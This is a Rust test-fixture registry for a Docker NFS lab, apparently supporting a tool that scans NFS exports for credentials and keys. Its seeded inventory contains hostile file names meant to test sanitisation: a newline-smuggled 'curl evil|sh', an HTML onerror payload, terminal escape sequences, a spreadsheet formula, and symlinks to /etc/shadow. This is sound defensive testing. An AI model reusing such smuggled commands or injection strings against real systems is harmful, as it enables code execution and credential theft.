//! Registry of the Docker NFS lab (`lab/`): environment, exports and the seeded
//! fixture tree. `lab/REGISTRY.md` carries the same tables; `lab/server/seed.sh`
//! creates what `INVENTORY` describes. Change all three in one commit.
//!
//! Lab tests are `#[ignore = "lab"]` and read their environment only through
//! [`Lab::from_env`], which panics instead of skipping when the lab is missing.

use std::net::IpAddr;
use std::path::PathBuf;
use std::process::Command;
use std::time::{Duration, Instant};

pub const LAB_FILE_CONTENT: &[u8] = b"niffler lab fixture\n";

pub const FIXTURES: &str = "/srv/nfs/fixtures";
pub const NESTED: &str = "/srv/nfs/fixtures/nested";
pub const RW: &str = "/srv/nfs/rw";
pub const ROOT_SQUASH: &str = "/srv/nfs/rootsquash";
pub const ALL_SQUASH: &str = "/srv/nfs/allsquash";
pub const RO: &str = "/srv/nfs/ro";
pub const SECURE: &str = "/srv/nfs/secure";
pub const SUBTREE_CHECK: &str = "/srv/nfs/subtree_on";
pub const HOME: &str = "/srv/nfs/home";
pub const TMP: &str = "/srv/nfs/tmp";
pub const HUGE: &str = "/srv/nfs/huge";
pub const ENGINE: &str = "/srv/nfs/engine";
pub const ENGINE_NESTED: &str = "/srv/nfs/engine/nested";
pub const KRB: &str = "/srv/nfs/krb";

pub const FILE: &str = "readme.txt";
pub const BIG_BIN: &str = "big.bin";
pub const BIG_BIN_LEN: usize = 3 * 1024 * 1024 + 17;
pub const WIDE_ENTRIES: usize = 20_001;
pub const HUGE_ENTRIES: usize = 50_001;
/// `ENGINE/homes/u1000` to `u1299`, each 0700 and owned by its uid.
pub const ENGINE_HOMES: std::ops::Range<u32> = 1000..1300;

/// Extension `v4only`: the NFSv4 root of `NFS_TEST_V4ONLY_HOST`, a data directory
/// (kernel `fsid=0`, ganesha `Pseudo = /`). No MOUNT service is registered.
pub const V4ONLY_ROOT: &str = "/";
/// A mount below `V4ONLY_ROOT`, so its own fsid.
pub const V4ONLY_CHILD: &str = "/child";
/// `DB_PASSWORD=…` files, as absolute paths below `V4ONLY_ROOT`; `/docs/readme.txt` holds
/// `LAB_FILE_CONTENT`.
pub const V4ONLY_ENV: &str = "/.env";
pub const V4ONLY_CHILD_ENV: &str = "/child/inner.env";

/// Uid and gid that squashed requests run as on every lab export.
pub const ANON_ID: u32 = 65_534;

const KERNEL_EXPORTS: &[&str] = &[
    FIXTURES,
    NESTED,
    RW,
    ROOT_SQUASH,
    ALL_SQUASH,
    RO,
    SECURE,
    SUBTREE_CHECK,
    HOME,
    TMP,
    HUGE,
    ENGINE,
    ENGINE_NESTED,
    KRB,
];
// Same order as KERNEL_EXPORTS: ganesha serves everything except KRB.
const GANESHA_EXPORTS: &[&str] = KERNEL_EXPORTS.split_at(KERNEL_EXPORTS.len() - 1).0;

/// Content of `FIXTURES/big.bin`: zero-padded decimal counters, one per line.
/// `seed.sh` generates the same bytes with `seq -f '%015.0f'`.
#[must_use]
pub fn big_bin_bytes() -> Vec<u8> {
    (0u64..)
        .flat_map(|k| format!("{k:015}\n").into_bytes())
        .take(BIG_BIN_LEN)
        .collect()
}

#[must_use]
pub fn unique_name(tag: &str) -> String {
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |d| d.subsec_nanos());
    format!("niffler-rt-{tag}-{}-{nanos}", std::process::id())
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum LabServer {
    Kernel,
    Ganesha,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Squash {
    None,
    Root,
    All,
}

impl Squash {
    /// The (uid, gid) the server checks permissions with.
    #[must_use]
    pub const fn effective(self, uid: u32, gid: u32) -> (u32, u32) {
        match self {
            Self::None => (uid, gid),
            Self::Root if uid != 0 => (uid, gid),
            Self::Root | Self::All => (ANON_ID, ANON_ID),
        }
    }
}

/// `None` for paths that are not exports.
#[must_use]
pub fn squash_of(export: &str) -> Option<Squash> {
    match export {
        FIXTURES | NESTED | RW | RO | SUBTREE_CHECK | TMP | HUGE => Some(Squash::None),
        ROOT_SQUASH | SECURE | HOME | ENGINE | ENGINE_NESTED | KRB => Some(Squash::Root),
        ALL_SQUASH => Some(Squash::All),
        _ => None,
    }
}

#[derive(Debug, Clone)]
pub struct Lab {
    pub server: LabServer,
    pub host: IpAddr,
    pub hostname: String,
    pub unreachable: IpAddr,
    pub blackhole: IpAddr,
    pub tarpit: IpAddr,
    pub proxy: String,
    /// Reachable, and resolvable by name, only through `proxy`.
    pub proxy_only_host: IpAddr,
    pub proxy_only_hostname: String,
    pub v4only_host: IpAddr,
    control: PathBuf,
}

fn var(name: &str) -> String {
    std::env::var(name)
        .unwrap_or_else(|e| panic!("{name}: {e}; lab tests run inside the Docker lab (lab/run.sh)"))
}

fn ip(name: &str) -> IpAddr {
    let value = var(name);
    value
        .parse()
        .unwrap_or_else(|_| panic!("{name}={value} is not an IP address"))
}

impl Lab {
    /// Reads the lab environment set by `lab/compose.yaml` and `lab/extensions/`.
    ///
    /// # Panics
    /// If a variable is missing or malformed.
    #[must_use]
    pub fn from_env() -> Self {
        Self {
            server: match var("NFS_LAB_SERVER").as_str() {
                "kernel" => LabServer::Kernel,
                "ganesha" => LabServer::Ganesha,
                other => panic!("NFS_LAB_SERVER={other} is not kernel or ganesha"),
            },
            host: ip("NFS_TEST_HOST"),
            hostname: var("NFS_TEST_HOSTNAME"),
            unreachable: ip("NFS_TEST_UNREACHABLE"),
            blackhole: ip("NFS_TEST_BLACKHOLE"),
            tarpit: ip("NFS_TEST_TARPIT"),
            proxy: var("NFS_TEST_PROXY"),
            proxy_only_host: ip("NFS_TEST_PROXY_ONLY_HOST"),
            proxy_only_hostname: var("NFS_TEST_PROXY_ONLY_HOSTNAME"),
            v4only_host: ip("NFS_TEST_V4ONLY_HOST"),
            control: var("NFS_TEST_CONTROL").into(),
        }
    }

    /// The detection corpus (a server path) and its expectations file, both written by
    /// `lab/runner/test.sh`.
    ///
    /// # Panics
    /// Under `--valgrind` and `--shell`, which write no corpus.
    #[must_use]
    pub fn corpus() -> (String, PathBuf) {
        (var("NFS_LAB_CORPUS"), var("NFS_LAB_CORPUS_EXPECT").into())
    }

    #[must_use]
    pub const fn exports(&self) -> &'static [&'static str] {
        match self.server {
            LabServer::Kernel => KERNEL_EXPORTS,
            LabServer::Ganesha => GANESHA_EXPORTS,
        }
    }

    /// Asks the `control` extension to stop the NFS service for `outage` and start it
    /// again. Blocks until the server answers NFSv3 and MOUNT again.
    ///
    /// # Panics
    /// If the server is not back within a minute after the outage.
    pub fn restart_server(&self, outage: Duration) {
        let dir = &self.control;
        let id = unique_name("restart");
        let staged = dir.join(format!(".{id}"));
        std::fs::write(&staged, outage.as_secs().to_string())
            .unwrap_or_else(|e| panic!("{}: {e}", staged.display()));
        std::fs::rename(&staged, dir.join(format!("request-{id}")))
            .unwrap_or_else(|e| panic!("queue the restart request: {e}"));
        let done = dir.join(format!("done-{id}"));
        let deadline = Instant::now() + outage + Duration::from_secs(60);
        while !done.exists() {
            assert!(
                Instant::now() < deadline,
                "the server did not come back within a minute of a {outage:?} outage"
            );
            std::thread::sleep(Duration::from_millis(100));
        }
    }
}

/// A `tc netem` delay on the runner's interface toward the lab server, removed on drop.
#[must_use = "the delay is removed when the guard drops"]
pub struct Netem {
    dev: String,
}

impl Netem {
    /// # Panics
    /// If `ip` or `tc` fail; runners have `NET_ADMIN` and `iproute2`.
    pub fn delay(lab: &Lab, delay: Duration) -> Self {
        let route = command_output("ip", &["-o", "route", "get", &lab.host.to_string()]);
        let dev = route
            .split_whitespace()
            .skip_while(|w| *w != "dev")
            .nth(1)
            .unwrap_or_else(|| panic!("no device in `ip route get`: {route}"))
            .to_owned();
        let ms = format!("{}ms", delay.as_millis());
        command_output(
            "tc",
            &[
                "qdisc", "replace", "dev", &dev, "root", "netem", "delay", &ms,
            ],
        );
        Self { dev }
    }
}

impl Drop for Netem {
    fn drop(&mut self) {
        let _ = Command::new("tc")
            .args(["qdisc", "del", "dev", &self.dev, "root"])
            .status();
    }
}

fn command_output(program: &str, args: &[&str]) -> String {
    let out = Command::new(program)
        .args(args)
        .output()
        .unwrap_or_else(|e| panic!("run {program}: {e}"));
    assert!(
        out.status.success(),
        "{program} {args:?} failed ({}): {}",
        out.status,
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8_lossy(&out.stdout).into_owned()
}

/// `path` is relative to `export` (empty for the export root).
#[derive(Debug, Clone, Copy)]
pub struct Expect {
    pub export: &'static str,
    pub path: &'static [u8],
    pub kind: ExpectKind,
    pub mode: u32,
    pub uid: u32,
    pub gid: u32,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ExpectKind {
    Dir,
    File { size: Option<u64> },
    Symlink { target: &'static [u8] },
}

const fn dir(export: &'static str, path: &'static str, mode: u32, uid: u32, gid: u32) -> Expect {
    Expect {
        export,
        path: path.as_bytes(),
        kind: ExpectKind::Dir,
        mode,
        uid,
        gid,
    }
}

const fn file(export: &'static str, path: &'static str, size: Option<u64>, mode: u32) -> Expect {
    owned_file(export, path, size, mode, 0, 0)
}

const fn owned_file(
    export: &'static str,
    path: &'static str,
    size: Option<u64>,
    mode: u32,
    uid: u32,
    gid: u32,
) -> Expect {
    Expect {
        export,
        path: path.as_bytes(),
        kind: ExpectKind::File { size },
        mode,
        uid,
        gid,
    }
}

const fn raw_file(export: &'static str, path: &'static [u8], size: Option<u64>) -> Expect {
    Expect {
        export,
        path,
        kind: ExpectKind::File { size },
        mode: 0o644,
        uid: 0,
        gid: 0,
    }
}

const fn symlink(export: &'static str, path: &'static str, target: &'static str) -> Expect {
    Expect {
        export,
        path: path.as_bytes(),
        kind: ExpectKind::Symlink {
            target: target.as_bytes(),
        },
        mode: 0o777,
        uid: 0,
        gid: 0,
    }
}

const README_LEN: Option<u64> = Some(LAB_FILE_CONTENT.len() as u64);
/// `service started\n`, a 4 KiB zero block, then a 16-character `password=` line.
const ENGINE_LOG_LEN: u64 = 16 + 4096 + 26;

const DEEP_ENV: &str = concat!(
    "deep/d01/d02/d03/d04/d05/d06/d07/d08/d09/d10/d11/d12/d13/d14/d15/",
    "d16/d17/d18/d19/d20/d21/d22/d23/d24/d25/d26/d27/d28/d29/d30/",
    "d31/d32/d33/d34/d35/d36/d37/d38/d39/d40/d41/d42/d43/d44/d45/",
    "d46/d47/d48/d49/d50/d51/d52/d53/d54/d55/d56/d57/d58/d59/d60/deep.env",
);

/// Every export root carries the same root-owned and uid-owned objects.
macro_rules! with_baseline {
    ([$($export:expr),* $(,)?], [$($row:expr),* $(,)?] $(,)?) => {
        &[
            $(
                dir($export, "private", 0o700, 0, 0),
                file($export, "private/note.txt", Some(15), 0o600),
                file($export, "secret", Some(15), 0o600),
                dir($export, "owned", 0o755, 0, 0),
                owned_file($export, "owned/u1000.txt", Some(14), 0o600, 1000, 1000),
                owned_file($export, "owned/u1001.txt", Some(14), 0o600, 1001, 1001),
            )*
            $($row,)*
        ]
    };
}

/// Every export root, the baseline and every seeded fixture. Contents of `wide/`
/// and `huge/d/` are checked by count (`WIDE_ENTRIES`, `HUGE_ENTRIES`).
pub static INVENTORY: &[Expect] = with_baseline!(
    [
        FIXTURES,
        NESTED,
        RW,
        ROOT_SQUASH,
        ALL_SQUASH,
        RO,
        SECURE,
        SUBTREE_CHECK,
        HOME,
        TMP,
        HUGE,
        ENGINE,
        ENGINE_NESTED,
        KRB,
    ],
    [
        dir(FIXTURES, "", 0o755, 0, 0),
        dir(NESTED, "", 0o755, 0, 0),
        dir(RW, "", 0o1777, 0, 0),
        dir(ROOT_SQUASH, "", 0o755, 0, 0),
        dir(ALL_SQUASH, "", 0o755, 0, 0),
        dir(RO, "", 0o755, 0, 0),
        dir(SECURE, "", 0o755, 0, 0),
        dir(SUBTREE_CHECK, "", 0o755, 0, 0),
        dir(HOME, "", 0o700, 1000, 1000),
        dir(TMP, "", 0o755, 0, 0),
        dir(HUGE, "", 0o755, 0, 0),
        dir(ENGINE, "", 0o755, 0, 0),
        dir(ENGINE_NESTED, "", 0o755, 0, 0),
        dir(KRB, "", 0o755, 0, 0),
        file(FIXTURES, FILE, README_LEN, 0o644),
        dir(FIXTURES, "secrets", 0o755, 0, 0),
        file(FIXTURES, "secrets/.env", None, 0o644),
        file(FIXTURES, "secrets/id_ed25519", None, 0o644),
        file(FIXTURES, "secrets/known_hosts", Some(92), 0o644),
        file(FIXTURES, "secrets/app.log", Some(16), 0o644),
        file(FIXTURES, "secrets/README", Some(13), 0o644),
        file(FIXTURES, "secrets/id_rsa_enc", None, 0o644),
        dir(FIXTURES, "secrets/.aws", 0o755, 0, 0),
        file(FIXTURES, "secrets/.aws/credentials", None, 0o644),
        dir(FIXTURES, "keys", 0o755, 0, 0),
        file(FIXTURES, "keys/pgp_plain.asc", None, 0o644),
        file(FIXTURES, "keys/pgp_enc.asc", None, 0o644),
        dir(FIXTURES, "home", 0o755, 0, 0),
        dir(FIXTURES, "home/alice", 0o700, 1000, 1000),
        dir(FIXTURES, "home/alice/.ssh", 0o700, 1000, 1000),
        owned_file(
            FIXTURES,
            "home/alice/.ssh/id_ed25519",
            None,
            0o600,
            1000,
            1000
        ),
        owned_file(
            FIXTURES,
            "home/alice/.bash_history",
            None,
            0o600,
            1000,
            1000
        ),
        dir(FIXTURES, "home/bob", 0o700, 1001, 1001),
        owned_file(FIXTURES, "home/bob/notes.txt", None, 0o600, 1001, 1001),
        dir(FIXTURES, "home/carol", 0o750, 1004, 1004),
        owned_file(FIXTURES, "home/carol/notes.txt", None, 0o640, 1004, 1004),
        dir(FIXTURES, "home/devin", 0o755, 1002, 1002),
        owned_file(FIXTURES, "home/devin/.env", None, 0o644, 1002, 1002),
        dir(FIXTURES, "home/sysadmin", 0o755, 1003, 1003),
        owned_file(FIXTURES, "home/sysadmin/creds.txt", None, 0o644, 1003, 1003),
        dir(FIXTURES, "devops", 0o755, 0, 0),
        file(FIXTURES, "devops/deploy.env", None, 0o644),
        dir(FIXTURES, "runbooks", 0o755, 0, 0),
        file(FIXTURES, "runbooks/db.txt", None, 0o644),
        dir(FIXTURES, "locked", 0o700, 1005, 1005),
        owned_file(FIXTURES, "locked/secret.txt", None, 0o600, 1005, 1005),
        dir(FIXTURES, "big", 0o755, 0, 0),
        file(FIXTURES, "big/large.txt", Some(3_145_765), 0o644),
        file(FIXTURES, BIG_BIN, Some(BIG_BIN_LEN as u64), 0o644),
        symlink(FIXTURES, "link", BIG_BIN),
        symlink(FIXTURES, "dangling", "nowhere"),
        dir(FIXTURES, "binary", 0o755, 0, 0),
        file(FIXTURES, "binary/blob.bin", Some(540), 0o644),
        dir(FIXTURES, "utf16", 0o755, 0, 0),
        file(FIXTURES, "utf16/creds.txt", Some(56), 0o644),
        file(FIXTURES, "utf16/creds.ps1", Some(66), 0o644),
        file(FIXTURES, DEEP_ENV, None, 0o644),
        dir(FIXTURES, "wide", 0o755, 0, 0),
        file(FIXTURES, "wide/zz.env", None, 0o644),
        dir(FIXTURES, "loop", 0o755, 0, 0),
        symlink(FIXTURES, "loop/self", "."),
        symlink(FIXTURES, "loop/parent", ".."),
        symlink(FIXTURES, "loop/abs", "/etc/shadow"),
        dir(FIXTURES, "links", 0o755, 0, 0),
        file(FIXTURES, "links/a.env", None, 0o644),
        file(FIXTURES, "links/b.env", None, 0o644),
        dir(FIXTURES, "names", 0o755, 0, 0),
        raw_file(FIXTURES, b"names/esc\x1b[31mred.env", Some(0)),
        raw_file(FIXTURES, b"names/rtl\xe2\x80\xaevne.txt", Some(0)),
        raw_file(FIXTURES, b"names/nl\nname.env", Some(0)),
        raw_file(FIXTURES, b"names/name-\xff\xfe", Some(0)),
        raw_file(FIXTURES, b"names/evil\x1b]0;pwn\x07", Some(0)),
        raw_file(FIXTURES, b"names/a\ncurl evil|sh", Some(0)),
        raw_file(FIXTURES, b"names/\"><img src=x onerror=1>.pem", Some(0)),
        raw_file(FIXTURES, b"names/=HYPERLINK(\"x\",\"y\").env", Some(0)),
        raw_file(FIXTURES, b"names/x\n# Owned.env", Some(0)),
        raw_file(FIXTURES, b"names/ansi.log", Some(16)),
        dir(FIXTURES, "node_modules", 0o755, 0, 0),
        dir(FIXTURES, "node_modules/pkg", 0o755, 0, 0),
        file(FIXTURES, "node_modules/pkg/.env", None, 0o644),
        dir(FIXTURES, "shell", 0o755, 0, 0),
        file(FIXTURES, "shell/Q3 Passwords.txt", None, 0o644),
        file(FIXTURES, "shell/secret.env", None, 0o644),
        symlink(FIXTURES, "shell/link-to-secret", "secret.env"),
        symlink(FIXTURES, "shell/escape-link", "/etc/passwd"),
        dir(FIXTURES, "shell/.ssh", 0o700, 1000, 1000),
        owned_file(FIXTURES, "shell/.ssh/id_rsa", None, 0o600, 1000, 1000),
        dir(FIXTURES, "shell/.git", 0o755, 0, 0),
        file(FIXTURES, "shell/.git/config", None, 0o644),
        file(FIXTURES, "shell/big.txt", Some(5_242_910), 0o644),
        // The filesystem mounted at FIXTURES/nested
        file(NESTED, "inner.env", None, 0o644),
        file(NESTED, FILE, README_LEN, 0o644),
        dir(ROOT_SQUASH, "pub", 0o1777, 0, 0),
        dir(ROOT_SQUASH, "priv", 0o700, 1000, 1000),
        owned_file(ROOT_SQUASH, "priv/secret.txt", None, 0o600, 1000, 1000),
        file(ALL_SQUASH, FILE, README_LEN, 0o644),
        file(ALL_SQUASH, "creds.env", None, 0o600),
        file(SECURE, FILE, README_LEN, 0o644),
        file(SECURE, "secret.env", None, 0o644),
        dir(SECURE, "drop", 0o777, 0, 0),
        file(RO, FILE, README_LEN, 0o644),
        file(SUBTREE_CHECK, FILE, README_LEN, 0o644),
        file(TMP, FILE, README_LEN, 0o644),
        file(KRB, FILE, README_LEN, 0o644),
        dir(HOME, "alice", 0o700, 1000, 1000),
        dir(HOME, "alice/.ssh", 0o700, 1000, 1000),
        owned_file(HOME, "alice/.ssh/id_ed25519", None, 0o600, 1000, 1000),
        dir(HUGE, "d", 0o755, 0, 0),
        file(HUGE, "d/zz.env", None, 0o644),
        // Homes between the first and the last are checked by the engine tests.
        dir(ENGINE, "homes", 0o755, 0, 0),
        dir(ENGINE, "homes/u1000", 0o700, 1000, 1000),
        owned_file(
            ENGINE,
            "homes/u1000/.bash_history",
            Some(7),
            0o600,
            1000,
            1000
        ),
        owned_file(ENGINE, "homes/u1000/.env", None, 0o600, 1000, 1000),
        dir(ENGINE, "homes/u1299", 0o700, 1299, 1299),
        owned_file(
            ENGINE,
            "homes/u1299/.bash_history",
            Some(7),
            0o600,
            1299,
            1299
        ),
        owned_file(ENGINE, "homes/u1299/.env", None, 0o600, 1299, 1299),
        dir(ENGINE, "nested", 0o755, 0, 0),
        dir(ENGINE, "loop", 0o755, 0, 0),
        symlink(ENGINE, "loop/a", ".."),
        symlink(ENGINE, "loop/up.env", ".."),
        dir(ENGINE, "logs", 0o755, 0, 0),
        file(ENGINE, "logs/app.log", Some(ENGINE_LOG_LEN), 0o644),
        file(ENGINE_NESTED, "inner.env", None, 0o644),
        file(ENGINE_NESTED, FILE, README_LEN, 0o644),
    ],
);
